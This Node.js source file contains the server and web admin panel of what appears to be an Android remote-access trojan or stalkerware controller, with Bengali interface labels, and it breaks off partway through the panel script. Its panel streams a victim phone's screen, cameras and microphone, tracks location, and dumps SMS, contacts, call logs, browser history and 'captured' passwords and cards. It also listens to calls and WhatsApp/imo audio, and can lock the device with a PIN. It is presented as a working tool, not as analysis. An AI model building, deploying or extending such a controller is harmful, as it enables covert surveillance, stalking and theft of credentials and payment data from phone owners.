'use strict';

const http = require('http');
const crypto = require('crypto');
const { WebSocketServer } = require('ws');

const PORT = process.env.PORT || 3000;
const AUTH = (process.env.TOKEN || '').trim();
const OFFLINE_TTL = 5 * 60 * 1000;
const UP_ACK_MS = 12000;

const devices = new Map();
const admins = new Set();
const transfers = new Map();
const upWait = new Map();
let tidSeq = 0;
let ridSeq = 0;

const nextTid = () => (++tidSeq) >>> 0;
const nextCid = () => 'c' + (++ridSeq);
const alive = ws => ws && ws.readyState === 1;

const safeName = n =>
  String(n || 'upload.bin').replace(/[\r\n"\\\/]/g, '_').slice(0, 180) || 'upload.bin';

/* ==================== AUTH ==================== */

function tokenOk(url) {
  if (!AUTH) return true;
  const t = url.searchParams.get('t');
  return t === AUTH;
}

/* ==================== STREAM OWNERSHIP ==================== */

const adminStreams = new Map();

const START_KIND = {
  screen_start: 'screen', cam_start: 'cam', mic_start: 'mic',
  snd_start: 'snd', call_live_on: 'call', voip_start: 'voip'
};
const STOP_KIND = {
  screen_stop: 'screen', cam_stop: 'cam', mic_stop: 'mic',
  snd_stop: 'snd', call_live_off: 'call', voip_stop: 'voip'
};
const STOP_CMD = {
  screen: 'screen_stop', cam: 'cam_stop', mic: 'mic_stop',
  snd: 'snd_stop', call: 'call_live_off', voip: 'voip_stop'
};

function addStream(ws, dev, kind) {
  let s = adminStreams.get(ws);
  if (!s) { s = new Set(); adminStreams.set(ws, s); }
  s.add(dev + '\u0000' + kind);
}

function delStream(ws, dev, kind) {
  const s = adminStreams.get(ws);
  if (s) s.delete(dev + '\u0000' + kind);
}

function kindHeld(dev, kind, except) {
  for (const [w, s] of adminStreams) {
    if (w === except) continue;
    if (alive(w) && s.has(dev + '\u0000' + kind)) return true;
  }
  return false;
}

function stopOrphanStreams(ws) {
  const s = adminStreams.get(ws);
  adminStreams.delete(ws);
  if (!s) return;
  for (const key of s) {
    const i = key.indexOf('\u0000');
    const dev = key.slice(0, i);
    const kind = key.slice(i + 1);
    if (kindHeld(dev, kind, ws)) continue;
    const d = devices.get(dev);
    if (d && alive(d.ws)) {
      try { d.ws.send(JSON.stringify({ type: 'cmd', cmd: STOP_CMD[kind] })); } catch (_) {}
    }
  }
}

/* ==================== MIME ==================== */

const MIME = {
  jpg: 'image/jpeg', jpeg: 'image/jpeg', png: 'image/png', webp: 'image/webp',
  gif: 'image/gif', bmp: 'image/bmp', heic: 'image/heic', heif: 'image/heic',
  mp4: 'video/mp4', m4v: 'video/mp4', webm: 'video/webm', mkv: 'video/x-matroska',
  '3gp': 'video/3gpp', mov: 'video/quicktime', avi: 'video/x-msvideo',
  mp3: 'audio/mpeg', m4a: 'audio/mp4', aac: 'audio/mp4', wav: 'audio/wav',
  ogg: 'audio/ogg', opus: 'audio/ogg', flac: 'audio/flac', amr: 'audio/amr',
  '3ga': 'audio/amr', pdf: 'application/pdf', txt: 'text/plain; charset=utf-8',
  log: 'text/plain; charset=utf-8', json: 'application/json; charset=utf-8',
  zip: 'application/zip', apk: 'application/vnd.android.package-archive'
};

function mimeOf(name) {
  const n = String(name || '').toLowerCase();
  const i = n.lastIndexOf('.');
  if (i < 0) return 'application/octet-stream';
  return MIME[n.slice(i + 1)] || 'application/octet-stream';
}

function parseRange(h) {
  if (!h) return null;
  const m = /bytes=(\d*)-(\d*)/.exec(String(h));
  if (!m) return null;
  const start = m[1] ? parseInt(m[1], 10) : 0;
  const end = m[2] ? parseInt(m[2], 10) : null;
  return { start, end, len: end != null ? Math.max(0, end - start + 1) : -1 };
}

/* ==================== HTML SHELL ==================== */

const PAGE = `<!doctype html>
<html lang="bn"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,viewport-fit=cover">
<title>PHCPW</title>
<style>
:root{--bg:#04060a;--pan:#0a0f17;--pan2:#101724;--ln:#1a2331;--tx:#e4eefc;--dim:#7b8ba4;
--ac:#38bdf8;--ac2:#a855f7;--ok:#22c55e;--rd:#ef4444;--glow:0 0 20px rgba(56,189,248,.4)}
*{box-sizing:border-box;margin:0;padding:0;-webkit-tap-highlight-color:transparent}
body{background:radial-gradient(900px 480px at 10% -8%,rgba(56,189,248,.13),transparent 60%),
radial-gradient(760px 440px at 94% 0%,rgba(168,85,247,.12),transparent 60%),var(--bg);
color:var(--tx);font:14px/1.5 -apple-system,Segoe UI,Roboto,sans-serif;min-height:100vh;
overscroll-behavior:none}
.hidden{display:none!important}.dim{color:var(--dim)}
#bar{position:sticky;top:0;z-index:40;display:flex;align-items:center;gap:9px;padding:9px 12px;
background:rgba(5,8,13,.94);border-bottom:1px solid var(--ln);backdrop-filter:blur(8px)}
.brand{font-weight:800;letter-spacing:.24em;font-size:12px;flex:1;
background:linear-gradient(90deg,var(--ac),var(--ac2));-webkit-background-clip:text;
background-clip:text;color:transparent}
.pill{font-size:10px;padding:4px 10px;border-radius:20px;border:1px solid var(--ln);
background:rgba(255,255,255,.04);color:var(--dim)}
.pill.on{color:#0b3;background:rgba(34,197,94,.16);border-color:rgba(34,197,94,.5)}
.pill.bad{color:#fca5a5;background:rgba(239,68,68,.14);border-color:rgba(239,68,68,.45)}
#err{background:rgba(239,68,68,.16);border-bottom:1px solid rgba(239,68,68,.5);color:#fecaca;
font:11px/1.5 monospace;padding:7px 11px;white-space:pre-wrap;word-break:break-word;z-index:50}
.view{padding:12px;max-width:1100px;margin:0 auto}
.title{font-size:15px;margin:4px 0 12px}
.grid{display:grid;grid-template-columns:repeat(auto-fill,minmax(160px,1fr));gap:10px}
.dev{background:var(--pan);border:1px solid var(--ln);border-radius:15px;padding:13px;
cursor:pointer;transition:.16s;position:relative}
.dev:hover{border-color:var(--ac);box-shadow:var(--glow);transform:translateY(-2px)}
.dev .m{font-weight:700;margin-bottom:3px;font-size:13px}
.dev .s{font-size:10px;color:var(--dim)}
.dev .dot{position:absolute;top:11px;right:11px;width:8px;height:8px;border-radius:50%;background:var(--rd)}
.dev.on .dot{background:var(--ok);box-shadow:0 0 9px var(--ok)}
.dev.off{opacity:.5}
.acards{display:grid;grid-template-columns:repeat(auto-fill,minmax(148px,1fr));gap:10px}
.ac{background:var(--pan);border:1px solid var(--ln);border-radius:15px;padding:15px 12px;
display:flex;flex-direction:column;gap:6px;cursor:pointer;transition:.16s}
.ac:active{transform:scale(.97);border-color:var(--ac)}
.ac .em{font-size:24px}.ac .nm{font-size:12.5px;font-weight:600}
.ac .sb{font-size:10px;color:var(--dim);line-height:1.35}
.ac.hot{border-color:rgba(56,189,248,.45);box-shadow:var(--glow)}
.sec{font-size:10px;letter-spacing:.18em;color:var(--dim);margin:16px 0 8px;text-transform:uppercase}
.act{position:fixed;inset:0;z-index:60;display:none;flex-direction:column;background:var(--bg)}
.act.on{display:flex}
.ahead{display:flex;align-items:center;gap:8px;padding:8px 11px;
background:rgba(5,8,13,.96);border-bottom:1px solid var(--ln)}
.atitle{flex:1;font-size:12px;font-weight:700;letter-spacing:.1em;color:#5fa8ff;
overflow:hidden;white-space:nowrap;text-overflow:ellipsis}
.stage{flex:1;min-height:0;background:#000;display:flex;align-items:center;justify-content:center;
overflow:hidden;position:relative}
#scrCv{display:block;max-width:100%;max-height:100%;touch-action:none}
#camCv{display:block;max-width:100%;max-height:100%}
.msg{position:absolute;color:var(--dim);font-size:12px;text-align:center;padding:0 20px}
.tools{display:flex;gap:6px;padding:7px;background:rgba(5,8,13,.97);
border-top:1px solid var(--ln);overflow-x:auto}
.tools.wrap{flex-wrap:wrap;overflow:visible}
.btn{padding:9px 12px;border-radius:11px;border:1px solid var(--ln);background:var(--pan2);
color:var(--tx);font-size:12.5px;cursor:pointer;white-space:nowrap;flex:0 0 auto}
.btn:hover{border-color:var(--ac)}.btn:active{transform:scale(.96)}
.btn.primary{background:linear-gradient(135deg,var(--ac),#2563eb);border-color:transparent;
color:#02121d;font-weight:700}
.btn.danger{background:rgba(239,68,68,.14);border-color:rgba(239,68,68,.45);color:#fca5a5}
.btn.ghost{background:transparent}.btn.on{background:rgba(34,197,94,.18);
border-color:var(--ok);color:#86efac}
.btn.key{flex:1;min-width:38px;display:flex;align-items:center;justify-content:center;
height:42px;font-size:15px;padding:0}
.kb{display:none;gap:6px;padding:7px 8px;background:rgba(5,8,13,.98);border-top:1px solid var(--ln)}
.kb.on{display:flex}
input{width:100%;padding:10px 12px;border-radius:11px;border:1px solid var(--ln);
background:rgba(0,0,0,.45);color:var(--tx);outline:none;font:inherit}
input:focus{border-color:var(--ac);box-shadow:var(--glow)}
.list{margin-top:10px;border:1px solid var(--ln);border-radius:14px;overflow:hidden;background:var(--pan)}
.item{display:flex;align-items:center;gap:10px;padding:11px 12px;
border-bottom:1px solid rgba(255,255,255,.05);cursor:pointer}
.item:last-child{border-bottom:0}.item:hover{background:rgba(56,189,248,.07)}
.item .ic{width:30px;height:30px;flex:0 0 30px;border-radius:9px;background:rgba(255,255,255,.06);
display:flex;align-items:center;justify-content:center}
.item .nm{flex:1;overflow:hidden;text-overflow:ellipsis;white-space:nowrap;font-size:13px}
.item .sz{font-size:11px;color:var(--dim)}.item .go{font-size:11px;color:var(--ac)}
.path{flex:1;font-size:11px;color:var(--dim);overflow:hidden;white-space:nowrap;
text-overflow:ellipsis;direction:rtl;text-align:left;align-self:center}
.out{white-space:pre-wrap;word-break:break-word;background:var(--pan);border:1px solid var(--ln);
border-radius:14px;padding:13px;max-height:66vh;overflow:auto;font-size:12px}
.cards{display:grid;grid-template-columns:repeat(auto-fill,minmax(150px,1fr));gap:9px}
.card{background:var(--pan);border:1px solid var(--ln);border-radius:13px;padding:11px}
.card b{display:block;font-size:10px;color:var(--dim);margin-bottom:3px;letter-spacing:.08em}
.rowbtns{display:flex;gap:7px;flex-wrap:wrap;margin-top:11px}
.vault{display:flex;flex-direction:column;gap:9px;margin-top:10px}
.vcard{background:var(--pan);border:1px solid var(--ln);border-left:3px solid var(--ac2);
border-radius:11px;padding:11px;font-size:12px;white-space:pre-wrap;word-break:break-word}
#map{height:56vh;min-height:280px;border:1px solid var(--ln);border-radius:14px;overflow:hidden;
display:flex;align-items:center;justify-content:center}
#map iframe{width:100%;height:100%;border:0}
.gal{display:grid;grid-template-columns:repeat(auto-fill,minmax(104px,1fr));gap:5px;margin-top:9px}
.gt{position:relative;aspect-ratio:1;border-radius:9px;overflow:hidden;background:#0d121c;cursor:pointer}
.gt img{width:100%;height:100%;object-fit:cover;display:block}
.gt .v{position:absolute;bottom:3px;right:4px;font-size:10px;background:rgba(0,0,0,.7);
padding:1px 5px;border-radius:5px}
.bk{display:flex;gap:7px;overflow-x:auto;padding-bottom:7px}
.bk div{flex:0 0 auto;padding:7px 11px;border-radius:9px;border:1px solid var(--ln);
background:var(--pan);font-size:11.5px;cursor:pointer;white-space:nowrap}
.bk div.act{border-color:var(--ac);color:var(--ac)}
#modal{position:fixed;inset:0;background:rgba(0,0,0,.85);display:none;align-items:center;
justify-content:center;z-index:80;padding:16px}
#modal.on{display:flex}
.mbox{width:min(400px,92vw);background:var(--pan);border:1px solid var(--ln);border-radius:16px;
padding:17px;display:flex;flex-direction:column;gap:9px;box-shadow:var(--glow)}
#sheet{position:fixed;inset:0;background:rgba(0,0,0,.6);z-index:84;display:none;align-items:flex-end}
#sheet.on{display:flex}
.sbox{width:100%;background:var(--pan);border-radius:18px 18px 0 0;padding:13px;
max-height:78vh;overflow-y:auto;display:flex;flex-direction:column;gap:3px}
.sbox .shead{font-size:12px;color:var(--dim);margin-bottom:7px;word-break:break-all}
.si{padding:12px 11px;border-radius:11px;cursor:pointer;font-size:13px;border:1px solid transparent}
.si:hover{background:rgba(255,255,255,.07)}.si.red{color:#fca5a5}
#viewer{position:fixed;inset:0;background:rgba(0,0,0,.97);z-index:88;display:none;flex-direction:column}
#viewer.on{display:flex}
.vbar{display:flex;align-items:center;gap:8px;padding:9px 13px;border-bottom:1px solid var(--ln)}
.vttl{flex:1;font-size:12px;color:var(--dim);overflow:hidden;text-overflow:ellipsis;white-space:nowrap}
.vbody{flex:1;display:flex;align-items:center;justify-content:center;padding:10px;overflow:auto}
#picker{position:fixed;inset:0;background:var(--bg);z-index:90;display:none;flex-direction:column}
#picker.on{display:flex}
#toast{position:fixed;left:50%;bottom:20px;transform:translateX(-50%) translateY(16px);
background:var(--pan2);border:1px solid var(--ac);box-shadow:var(--glow);padding:9px 15px;
border-radius:11px;font-size:12px;opacity:0;pointer-events:none;transition:.22s;z-index:95}
#toast.on{opacity:1;transform:translateX(-50%) translateY(0)}
</style></head><body>

<header id="bar">
<div class="brand">PHCPW</div>
<div id="st" class="pill">starting</div>
<button id="back" class="btn ghost hidden">← Back</button>
</header>
<div id="err" class="hidden"></div>

<main id="devices" class="view">
<h2 class="title">Devices</h2>
<div id="dg" class="grid"></div>
<p id="de" class="dim">No device connected.</p>
</main>

<main id="panel" class="view hidden">
<div id="phead"></div>
<div id="body"></div>
</main>

<div class="act" id="actScreen">
<div class="ahead"><button class="btn ghost" id="aBack1">←</button>
<div class="atitle" id="aT1">LIVE SCREEN</div>
<div class="pill" id="aDot1">—</div></div>
<div class="stage"><canvas id="scrCv" width="540" height="1100"></canvas>
<div class="msg" id="scrMsg">connecting…</div></div>
<div class="kb" id="kb"><input id="stx" placeholder="type here" autocomplete="off">
<button class="btn primary" id="ssend">↵</button></div>
<div class="tools">
<button class="btn key" data-k="back">◀</button>
<button class="btn key" data-k="home">⌂</button>
<button class="btn key" data-k="recents">▣</button>
<button class="btn key" data-k="notif">🔔</button>
<button class="btn key" id="kbBtn">⌨</button>
<button class="btn key" data-k="del">⌫</button>
<button class="btn key" data-k="lock">🔒</button>
</div>
<div class="tools">
<button class="btn" id="sndBtn">🔊 Play sound</button>
<button class="btn" id="srec">● Record</button>
<button class="btn ghost" id="sstop">Stop</button>
</div>
</div>

<div class="act" id="actCam">
<div class="ahead"><button class="btn ghost" id="aBack2">←</button>
<div class="atitle" id="aT2">LIVE CAMERA</div>
<div class="pill" id="aDot2">—</div></div>
<div class="stage"><canvas id="camCv" width="720" height="960"></canvas>
<div class="msg" id="camMsg">connecting…</div></div>
<div class="tools">
<button class="btn" id="cf">🤳 Front</button>
<button class="btn" id="cb">📷 Back</button>
<button class="btn" id="cm">🎤 Audio</button>
<button class="btn" id="cr">● Record</button>
<button class="btn ghost" id="cs">Stop</button>
</div>
</div>

<div class="act" id="actMic">
<div class="ahead"><button class="btn ghost" id="aBack3">←</button>
<div class="atitle" id="aT3">LIVE AUDIO</div>
<div class="pill" id="aDot3">—</div></div>
<div class="stage"><div class="msg" id="micMsg">starting microphone…</div></div>
<div class="tools wrap">
<button class="btn on" id="micLive">🎤 Live mic</button>
<button class="btn" id="micPlay">🔊 Play sound</button>
<button class="btn" id="micRec">● Record</button>
<button class="btn ghost" id="micStop">Stop</button>
</div>
</div>

<div id="viewer">
<div class="vbar"><div id="vttl" class="vttl"></div>
<button id="vdl" class="btn">⬇</button><button id="vclose" class="btn">✕</button></div>
<div id="vbody" class="vbody"></div>
</div>

<div id="sheet"><div class="sbox">
<div id="shead" class="shead"></div><div id="sitems"></div>
<button class="btn" id="sclose" style="margin-top:8px">Close</button>
</div></div>

<div id="picker">
<div class="vbar"><div id="pttl" class="vttl">Choose folder</div>
<button id="pok" class="btn primary">Use this</button><button id="pclose" class="btn">✕</button></div>
<div class="tools"><button class="btn" id="pup">⬆</button>
<div id="ppath" class="path">/</div><button class="btn" id="pmk">＋</button></div>
<div class="bk" id="pquick" style="padding:8px 12px 0"></div>
<div class="list" id="plist" style="margin:10px 12px"></div>
</div>

<div id="modal"><div class="mbox">
<div id="mt" class="dim"></div><div id="mbody"></div><input id="mi">
<div class="rowbtns"><button class="btn primary" id="mok">OK</button>
<button class="btn" id="mno">Cancel</button></div></div></div>

<input id="wallFile" type="file" accept="image/*" hidden>
<div id="toast"></div>

<script><!--APPJS--></script>
</body></html>`;

/* ==================== PANEL APP ==================== */

const APPJS = `(function(){
'use strict';
window.__appReady=false;

var TOK=(new URLSearchParams(location.search)).get('t')||'';
function tq(extra){ return TOK?('&t='+encodeURIComponent(TOK)+(extra?('&'+extra):'')):(extra?('&'+extra):''); }

function showErr(m){
  var e=document.getElementById('err');
  if(!e)return;
  if(!m){e.classList.add('hidden');e.textContent='';return;}
  e.textContent=String(m);
  e.classList.remove('hidden');
}
window.onerror=function(m,src,l,c){showErr('JS error: '+m+'  @'+l+':'+c);};
window.addEventListener('unhandledrejection',function(e){
  showErr('Promise: '+((e.reason&&e.reason.message)||e.reason));
});

var ws=null,devices=[],cur=null,pending={},rid=0;
var streams={screen:false,cam:false,mic:false,snd:false,call:false,voip:false};
var actx=null,micGain=null,sndGain=null,micDest=null,sndDest=null,micStream=null,sndStream=null;
var playAtMic=0,playAtSnd=0;
var rec=null,recChunks=[],recKind='',toastT=null,askCb=null;
var curEnc='',curPath='',upPath='';
var scrCv=null,camCv=null,viewUrl=null,curView=null;
var map=null,marker=null,mapReady=false,leafletState=0,lastLoc=null;
var galPage=0,galBucket='';
var wsOpen=false,reconnectT=null,watchdog=null;
var pickCb=null,pickEnc='',pickPath='',pickUp='';
var scrLoop=null,camLoop=null,micLoop=null;

function $(id){return document.getElementById(id);}
function setTxt(id,v){var e=$(id);if(e)e.textContent=v;}
function setState(t,cls){
  var e=$('st');if(!e)return;
  e.textContent=t;e.className='pill'+(cls?' '+cls:'');
}
function toast(m){
  var t=$('toast');if(!t)return;
  t.textContent=m;t.classList.add('on');
  clearTimeout(toastT);toastT=setTimeout(function(){t.classList.remove('on')},2100);
}
function ask(title,cb){
  showErr('');
  setTxt('mt',title);
  $('mi').value='';
  $('mbody').innerHTML='';
  $('modal').classList.add('on');
  $('mi').focus();askCb=cb;
}
function showModal(h){
  setTxt('mt','');
  $('mbody').innerHTML=h;
  $('mi').value='';
  $('modal').classList.add('on');
}
function closeModal(){
  $('modal').classList.remove('on');
  $('mbody').innerHTML='';
  $('mi').value='';
  askCb=null;
}
function sheet(title,items){
  setTxt('shead',title||'');
  var box=$('sitems');box.innerHTML='';
  items.forEach(function(it){
    if(!it)return;
    var d=document.createElement('div');
    d.className='si'+(it.red?' red':'');
    d.textContent=it.label;
    d.onclick=function(){closeSheet();if(it.fn)it.fn();};
    box.appendChild(d);
  });
  $('sheet').classList.add('on');
}
function closeSheet(){$('sheet').classList.remove('on');}

/* ---------- leaflet ---------- */
function needLeaflet(cb){
  if(typeof L!=='undefined')return cb(true);
  if(leafletState===2)return cb(false);
  if(leafletState===1)return setTimeout(function(){needLeaflet(cb)},300);
  leafletState=1;
  var css=document.createElement('link');
  css.rel='stylesheet';css.href='https://unpkg.com/leaflet@1.9.4/dist/leaflet.css';
  document.head.appendChild(css);
  var s=document.createElement('script');
  s.src='https://unpkg.com/leaflet@1.9.4/dist/leaflet.js';
  s.async=true;
  s.onload=function(){leafletState=2;cb(true)};
  s.onerror=function(){leafletState=2;cb(false)};
  document.head.appendChild(s);
  setTimeout(function(){
    if(typeof L==='undefined'&&leafletState===1){leafletState=2;cb(false)}
  },7000);
}

/* ---------- websocket ---------- */
function connect(){
  clearTimeout(reconnectT);
  if(ws){try{ws.onclose=null;ws.onerror=null;ws.close()}catch(e){}}
  ws=null;wsOpen=false;
  var proto=location.protocol==='https:'?'wss:':'ws:';
  var url=proto+'//'+location.host+'/ws'+(TOK?('?t='+encodeURIComponent(TOK)):'');
  setState('connecting');
  try{ws=new WebSocket(url);}
  catch(e){setState('ws blocked','bad');reconnectT=setTimeout(connect,2500);return;}
  ws.binaryType='arraybuffer';

  clearTimeout(watchdog);
  watchdog=setTimeout(function(){
    if(!wsOpen){setState('no handshake','bad');try{ws.close()}catch(e){}}
  },8000);

  ws.onopen=function(){
    wsOpen=true;clearTimeout(watchdog);
    setState('connected','on');
    try{ws.send(JSON.stringify({type:'hello',role:'admin'}))}catch(e){}
  };
  ws.onerror=function(){if(!wsOpen)setState('ws error','bad')};
  ws.onclose=function(ev){
    var was=wsOpen;
    wsOpen=false;clearTimeout(watchdog);
    if(was)setState('reconnecting');
    else setState('reconnecting ('+(ev&&ev.code||'?')+')','bad');
    reconnectT=setTimeout(connect,1800);
  };
  ws.onmessage=function(ev){
    if(typeof ev.data==='string'){
      var m=null;
      try{m=JSON.parse(ev.data)}catch(e){return}
      route(m);return;
    }
    onBin(new Uint8Array(ev.data));
  };
}

function route(m){
  if(!m)return;
  if(m.type==='devices')return renderDevices(m.list);
  if(m.type==='status'){var d=find(m.id);if(d)d.online=m.online;return renderDevices(devices);}
  if(m.type==='res'){var cb=pending[m.id];if(cb){delete pending[m.id];cb(m);}}
  if(m.type==='loc')return onLoc(m);
  if(m.type==='call')return onCall(m);
}
function find(id){
  for(var i=0;i<devices.length;i++)if(devices[i].id===id)return devices[i];
  return null;
}

function cmd(name,args,ms){
  return new Promise(function(res){
    if(!cur)return res({ok:false,err:'no device'});
    if(!ws||ws.readyState!==1)return res({ok:false,err:'offline'});
    var id=String(++rid);
    pending[id]=res;
    try{ws.send(JSON.stringify({type:'cmd',id:id,device:cur,cmd:name,args:args||{}}));}
    catch(e){delete pending[id];return res({ok:false,err:'send'});}
    setTimeout(function(){
      if(pending[id]){delete pending[id];res({ok:false,err:'timeout'})}
    },ms||20000);
  });
}

function onBin(u8){
  if(u8.length<5)return;
  var t=String.fromCharCode(u8[0]),body=u8.subarray(5);
  if(t==='S')return draw(body,scrCv);
  if(t==='C')return draw(body,camCv);
  if(t==='M')return feed(body,'mic');
  if(t==='L')return feed(body,'mic');
  if(t==='P')return feed(body,'snd');
}

/* letterboxed + cleared draw — no ghost, no stuck frame */
function draw(bytes,cv){
  if(!cv||!cv.parentElement)return;
  var url=URL.createObjectURL(new Blob([bytes],{type:'image/jpeg'}));
  var img=new Image();
  img.onload=function(){
    var box=cv.parentElement;
    var cw=Math.max(1,box.clientWidth);
    var chh=Math.max(1,box.clientHeight);
    if(cv.width!==cw||cv.height!==chh){cv.width=cw;cv.height=chh;}
    var ctx=cv.getContext('2d');
    ctx.clearRect(0,0,cv.width,cv.height);
    var s=Math.min(cv.width/img.naturalWidth,cv.height/img.naturalHeight);
    var w=img.naturalWidth*s,h=img.naturalHeight*s;
    var x=(cv.width-w)/2,y=(cv.height-h)/2;
    ctx.drawImage(img,x,y,w,h);
    cv._r={x:x,y:y,w:w,h:h};
    URL.revokeObjectURL(url);
  };
  img.onerror=function(){URL.revokeObjectURL(url)};
  img.src=url;
}

function audioInit(){
  if(actx)return;
  try{actx=new (window.AudioContext||window.webkitAudioContext)({sampleRate:16000});}
  catch(e){return;}
  micGain=actx.createGain();sndGain=actx.createGain();
  micDest=actx.createMediaStreamDestination();sndDest=actx.createMediaStreamDestination();
  micGain.connect(actx.destination);micGain.connect(micDest);
  sndGain.connect(actx.destination);sndGain.connect(sndDest);
  micStream=micDest.stream;sndStream=sndDest.stream;
  playAtMic=actx.currentTime;playAtSnd=actx.currentTime;
}

function feed(bytes,kind){
  audioInit();
  if(!actx)return;
  if(actx.state==='suspended')actx.resume();
  var n=bytes.length>>1;
  if(!n)return;
  var dv=new DataView(bytes.buffer,bytes.byteOffset,bytes.byteLength);
  var f=new Float32Array(n);
  for(var i=0;i<n;i++)f[i]=dv.getInt16(i*2,true)/32768;
  var buf=actx.createBuffer(1,n,16000);
  buf.copyToChannel(f,0);
  var src=actx.createBufferSource();
  src.buffer=buf;
  var isSnd=(kind==='snd');
  src.connect(isSnd?sndGain:micGain);
  var now=actx.currentTime;
  var at=isSnd?playAtSnd:playAtMic;
  if(at<now)at=now;
  src.start(at);
  if(isSnd)playAtSnd=at+buf.duration; else playAtMic=at+buf.duration;
}

function startRec(kind,cv){
  var s=new MediaStream();
  if(cv)s.addTrack(cv.captureStream(12).getVideoTracks()[0]);
  var a=(kind==='mic')?micStream:sndStream;
  if(a)a.getAudioTracks().forEach(function(t){s.addTrack(t)});
  if(!s.getTracks().length)return toast('nothing to record');
  recChunks=[];recKind=kind;
  rec=new MediaRecorder(s,{mimeType:'video/webm'});
  rec.ondataavailable=function(e){if(e.data.size)recChunks.push(e.data)};
  rec.onstop=function(){
    var u=URL.createObjectURL(new Blob(recChunks,{type:'video/webm'}));
    var a2=document.createElement('a');
    a2.href=u;a2.download='phcpw_'+recKind+'_'+Date.now()+'.webm';a2.click();
    setTimeout(function(){URL.revokeObjectURL(u)},8000);
    toast('saved');
  };
  rec.start(1000);
  toast('recording');
}
function stopRec(){if(rec&&rec.state!=='inactive')rec.stop();rec=null;}

function renderDevices(list){
  devices=list||[];
  var g=$('dg');
  if(!g)return;
  g.innerHTML='';
  var de=$('de');
  if(de)de.classList.toggle('hidden',devices.length>0);
  devices.forEach(function(d){
    var c=document.createElement('div');
    c.className='dev '+(d.online?'on':'off');
    var dot=document.createElement('div');dot.className='dot';
    var m=document.createElement('div');m.className='m';
    m.textContent=(d.info&&d.info.model)||d.id;
    var s=document.createElement('div');s.className='s';
    s.textContent='Android '+((d.info&&d.info.android)||'?')+' · '+((d.info&&d.info.batt)||'?')+'%';
    c.appendChild(dot);c.appendChild(m);c.appendChild(s);
    c.onclick=function(){openDevice(d.id)};
    g.appendChild(c);
  });
}

function openDevice(id){
  cur=id;showErr('');
  $('devices').classList.add('hidden');
  $('panel').classList.remove('hidden');
  $('back').classList.remove('hidden');
  if(ws&&ws.readyState===1)ws.send(JSON.stringify({type:'sub',id:id}));
  home();
}

function goBack(){
  stopAll();closeAct();closeView();closeSheet();
  cur=null;
  $('panel').classList.add('hidden');
  $('devices').classList.remove('hidden');
  $('back').classList.add('hidden');
}

function closeAct(){
  ['actScreen','actCam','actMic'].forEach(function(i){var e=$(i);if(e)e.classList.remove('on')});
  if(scrLoop){clearInterval(scrLoop);scrLoop=null;}
  if(camLoop){clearInterval(camLoop);camLoop=null;}
  if(micLoop){clearInterval(micLoop);micLoop=null;}
}

var HOME=[
  {sec:'Live'},
  {k:'screen',em:'🖥',nm:'Live Screen',sb:'দেখুন ও ফোন কন্ট্রোল করুন',hot:true,fn:openScreen},
  {k:'cam',em:'📷',nm:'Live Camera',sb:'ফ্রন্ট / ব্যাক ক্যামেরা',hot:true,fn:openCam},
  {k:'mic',em:'🎧',nm:'Live Audio',sb:'মাইক শুনুন · কথা বলুন',hot:true,fn:openMic},
  {k:'loc',em:'📍',nm:'Location',sb:'লাইভ ট্র্যাকিং · ম্যাপ',fn:function(){tab('loc')}},
  {sec:'Capture'},
  {k:'shot',em:'📸',nm:'Screenshot',sb:'এখনই স্ক্রিনশট',fn:function(){shot()}},
  {k:'rec',em:'⏺',nm:'Screen record',sb:'১০s / ৩০s / ১মি',fn:function(){recMenu()}},
  {k:'lock',em:'🔒',nm:'Lock device',sb:'PIN দিয়ে আনলক',fn:function(){lockMenu()}},
  {k:'gal',em:'🖼',nm:'Gallery',sb:'ছবি ও ভিডিও',fn:function(){tab('gal')}},
  {sec:'Data'},
  {k:'files',em:'🗂',nm:'Files',sb:'ব্রাউজ · আপলোড · ডাউনলোড',fn:function(){tab('files')}},
  {k:'trash',em:'🗑',nm:'Trash',sb:'মুছে ফেলা আইটেম',fn:function(){tab('trash')}},
  {k:'vault',em:'🔑',nm:'Passwords',sb:'ক্যাপচার্ড লগইন · কার্ড',fn:function(){tab('vault')}},
  {k:'acct',em:'👤',nm:'Accounts',sb:'ডিভাইস অ্যাকাউন্ট',fn:function(){tab('acct')}},
  {k:'contacts',em:'📇',nm:'Contacts',sb:'ফোনবুক ডাম্প',fn:function(){txt('contacts')}},
  {k:'sms',em:'💬',nm:'SMS',sb:'ইনবক্স ডাম্প',fn:function(){txt('sms')}},
  {k:'calls',em:'📞',nm:'Call log',sb:'কল হিস্ট্রি',fn:function(){txt('calls')}},
  {k:'call',em:'☎️',nm:'Calls',sb:'রেকর্ড · লাইভ লিসেন',fn:function(){tab('call')}},
  {k:'voip',em:'📱',nm:'App calls',sb:'WhatsApp / imo অডিও',fn:function(){tab('voip')}},
  {k:'hist',em:'🌐',nm:'History',sb:'ব্রাউজার হিস্ট্রি',fn:function(){txt('history')}},
  {sec:'System'},
  {k:'info',em:'ℹ️',nm:'Device info',sb:'ব্যাটারি · স্টোরেজ',fn:function(){tab('ov')}},
  {k:'perm',em:'✅',nm:'Permissions',sb:'পারমিশন চেক ও রিকোয়েস্ট',fn:function(){tab('perms')}},
  {k:'pin',em:'🔐',nm:'Lock PIN',sb:'দেখুন · বদলান',fn:function(){pinTab()}},
  {k:'restart',em:'🔄',nm:'Restart bot',sb:'সার্ভিস রিস্টার্ট',fn:function(){
    if(confirm('Restart bot?')){cmd('restart');toast('restarting')}
  }}
];

function home(){
  closeAct();
  setTxt('phead','');
  var b=$('body');
  b.innerHTML='';
  var g=document.createElement('div');
  g.className='acards';
  HOME.forEach(function(it){
    if(it.sec){
      var s=document.createElement('div');
      s.className='sec';s.textContent=it.sec;
      b.appendChild(s);
      var g2=document.createElement('div');
      g2.className='acards';
      g2.id='g_'+it.sec;
      b.appendChild(g2);
      g=g2;
      return;
    }
    var c=document.createElement('div');
    c.className='ac'+(it.hot?' hot':'');
    var em=document.createElement('div');em.className='em';em.textContent=it.em;
    var nm=document.createElement('div');nm.className='nm';nm.textContent=it.nm;
    var sb=document.createElement('div');sb.className='sb';sb.textContent=it.sb;
    c.appendChild(em);c.appendChild(nm);c.appendChild(sb);
    c.onclick=function(){it.fn()};
    g.appendChild(c);
  });
}

/* ---------- screen activity ---------- */
function openScreen(){
  closeAct();
  $('actScreen').classList.add('on');
  scrCv=$('scrCv');
  var cv=scrCv;
  cv.width=Math.max(1,cv.parentElement.clientWidth);
  cv.height=Math.max(1,cv.parentElement.clientHeight);
  setTxt('scrMsg','connecting…');
  $('scrMsg').style.display='block';
  cmd('screen_start');
  streams.screen=true;
  scrLoop=setInterval(scr,150);
  scr();

